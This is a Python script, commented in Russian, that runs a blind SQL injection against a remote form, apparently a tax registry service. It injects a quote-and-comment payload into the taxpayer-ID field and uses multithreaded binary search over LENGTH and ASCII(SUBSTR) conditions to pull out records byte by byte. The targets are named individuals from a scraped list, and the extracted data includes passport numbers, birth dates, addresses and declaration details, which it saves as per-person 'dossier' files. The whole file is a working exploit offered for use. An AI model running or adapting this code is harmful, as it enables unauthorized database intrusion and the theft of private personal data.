"""Технический вывод по одному субъекту: все доступные данные (F-14).

Стадия 1 — поиск субъекта, у которого в декларации заполнена дата рождения
(DROZHD в TNS04001): из выгруженного реестра берутся пары УНП+ФИО, по каждой
идёт одна проба. Стадия 2 — чтение строки реестра и строки декларации целиком.

    python3 tools/grp/dossier.py find 16      # найти субъекта с датой рождения
    python3 tools/grp/dossier.py read <УНП>    # прочитать всё по субъекту
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
PEOPLE = os.path.join(ROOT, 'data', 'grp', 'people.jsonl')
MAX = 100


def probe(unp, fio, cond, retries=2):
    """Одна проба: якорная форма <УНП>'AND <cond>-- в слоте УНП."""
    body = "%s'AND %s--" % (unp, cond)
    if len(body.encode('utf-8')) > MAX:
        raise ValueError('условие не помещается: %d B' % len(body.encode('utf-8')))
    for attempt in range(retries + 1):
        try:
            ok, elapsed = pa._post(fio, body)
            pa.STATS['requests'] += 1
            pa.STATS['seconds'] += elapsed
            return ok
        except Exception:
            if attempt == retries:
                raise
            import time
            time.sleep(0.5)
    return False


def people(step=1):
    out = []
    with open(PEOPLE, encoding='utf-8') as fh:
        for line in fh:
            line = line.strip()
            if line:
                out.append(json.loads(line))
    return out[::step]


def find(step=16):
    """Ищем субъекта с заполненной датой рождения в TNS04001."""
    cand = people(step)
    checks = [
        ('DROZHD', "EXISTS(SELECT 1 FROM TNS04001 WHERE CUNPF='%s' AND DROZHD IS NOT NULL)"),
        ('row', "EXISTS(SELECT 1 FROM TNS04001 WHERE CUNPF='%s')"),
        ('DREGR', "EXISTS(SELECT 1 FROM TNS04001 WHERE CUNPF='%s' AND DREGR IS NOT NULL)"),
    ]

    def one(rec):
        res = {'unp': rec['unp'], 'full_name': rec['full_name']}
        for name, tpl in checks:
            try:
                res[name] = probe(rec['unp'], rec['full_name'], tpl % rec['unp'])
            except Exception as exc:  # noqa: BLE001
                res[name] = 'ошибка: %s' % exc
        return res

    with ThreadPoolExecutor(max_workers=8) as pool:
        rows = list(pool.map(one, cand))
    for row in rows:
        print('%-11s %-34s DROZHD=%-5s DREGR=%-5s row=%s' % (
            row['unp'], row['full_name'], row['DROZHD'], row['DREGR'], row['row']))
    out = os.path.join(ROOT, 'data', 'grp', 'dossier_find.json')
    with open(out, 'w', encoding='utf-8') as fh:
        json.dump(rows, fh, ensure_ascii=False, indent=1)
    print('записано:', out)


def read(unp, fio):
    """Читаем строку реестра и строку декларации целиком."""
    from concurrent.futures import ThreadPoolExecutor

    def value(expr, maxlen=80):
        def at_least(v):
            cond = 'LENGTH(%s)BETWEEN %d AND 999' % (expr, v)
            return probe(unp, fio, cond)
        if not at_least(1):
            return ''
        lo, hi = 1, maxlen
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if at_least(mid):
                lo = mid
            else:
                hi = mid - 1
        length = lo

        def byte_at(p):
            def rng(a, b):
                return probe(unp, fio, 'ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, p, a, b))
            if not rng(1, 255):
                return None
            lo, hi = 1, 255
            while lo < hi:
                mid = (lo + hi + 1) // 2
                if rng(mid, 255):
                    lo = mid
                else:
                    hi = mid - 1
            return lo

        with ThreadPoolExecutor(max_workers=12) as pool:
            raw = list(pool.map(byte_at, range(1, length + 1)))
        return bytes(b if b else 0x3f for b in raw).decode('cp1251', 'replace')

    reg = {}
    for col in ['PASP', 'CLN', 'STATE', 'IMNS', 'UPDATE_DATE']:
        reg[col] = value(col)
    print('реестр:', json.dumps(reg, ensure_ascii=False))

    cln = reg.get('CLN') or ''
    decl = {}
    if cln:
        sub = "(SELECT %%s FROM TNS04001 WHERE CLN='%s')" % cln
        for col in ['DROZHD', 'DREGR', 'VPADRES', 'VNAIMP', 'DREG', 'DOP', 'NKUZ',
                    'CTPL', 'CSTATUS', 'NNS04001', 'VUSER']:
            try:
                decl[col] = value(sub % col, maxlen=60)
            except Exception as exc:  # noqa: BLE001
                decl[col] = 'ошибка: %s' % exc
    print('декларация:', json.dumps(decl, ensure_ascii=False))
    out = os.path.join(ROOT, 'data', 'grp', 'dossier_%s.json' % unp)
    with open(out, 'w', encoding='utf-8') as fh:
        json.dump({'unp': unp, 'full_name': fio, 'registry': reg, 'declaration': decl,
                   'requests': pa.STATS['requests'], 'seconds': round(pa.STATS['seconds'], 1)},
                  fh, ensure_ascii=False, indent=1)
    print('записано:', out)


if __name__ == '__main__':
    cmd = sys.argv[1] if len(sys.argv) > 1 else 'find'
    if cmd == 'find':
        find(int(sys.argv[2]) if len(sys.argv) > 2 else 16)
    elif cmd == 'read':
        unp = sys.argv[2]
        fio = sys.argv[3]
        read(unp, fio)
